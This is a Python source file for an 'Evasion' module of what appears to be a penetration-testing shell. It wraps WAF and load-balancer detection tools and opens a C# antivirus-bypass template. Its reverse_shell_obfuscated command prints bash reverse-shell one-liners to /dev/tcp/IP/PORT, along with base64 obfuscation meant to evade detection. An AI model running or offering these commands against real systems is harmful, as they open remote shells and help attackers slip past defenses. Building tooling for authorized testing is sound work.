"""Evasion module — thin cmd2 adapter over ``services.evasion``.

Tool launches (lbd, wafw00f) delegate to the service layer; the C# template
editor and the reverse-shell cheatsheet stay here as UI-only actions.
"""

from __future__ import annotations

import platform

import cmd2
from cmd2 import with_default_category

import utils.string_format as sf
from services.evasion import MODULE
from services.base import ToolInputError
from utils.base_shell import BaseShell

PLATFORM_SYSTEM = platform.system()


@with_default_category("Main commands")
class EvasionShell(BaseShell):
    def __init__(self):
        super().__init__("Evasion", "Evasion & WAF detection")
        self.url = ""
        self.domain = ""
        self.wordlist = ""
        self.add_settable(cmd2.Settable("url", str, "Target URL", self))
        self.add_settable(cmd2.Settable("wordlist", str, "Wordlist file path", self, completer=cmd2.Cmd.path_complete))
        self.add_settable(cmd2.Settable("domain", str, "Target domain", self))
        self.do_help("-v")

    def _dispatch(self, action_name: str) -> None:
        params = {"url": self.url, "domain": self.domain}
        try:
            commands = MODULE.actions[action_name].plan(params, self.results_dir)
        except ToolInputError as exc:
            self.perror(str(exc))
            return
        for command in commands:
            self.run(command.argv, command.save_path, cwd=command.cwd)

    def do_lb_detector(self, arg):
        "Load Balancer Detector (lbd)"
        self._dispatch("lb_detector")

    def do_waf_detector(self, arg):
        "WAF detection (wafw00f)"
        self._dispatch("waf_detector")

    def do_csharp_bypass(self, arg):
        "Open C# AV bypass template"
        self.do_edit("./Evasion/Windows_Exec_ByPass.cs")

    def do_reverse_shell_obfuscated(self, arg):
        "Generate obfuscated reverse shell command"
        print(sf.info("Obfuscated bash reverse shell:"))
        print("  bash -c 'exec bash -i &>/dev/tcp/IP/PORT <&1'")
        print("  # Use base64 encoding to evade detection:")
        print('  echo "bash -i >& /dev/tcp/IP/PORT 0>&1" | base64')
        print("  # Then: echo <base64> | base64 -d | bash")


def main():
    EvasionShell().cmdloop()
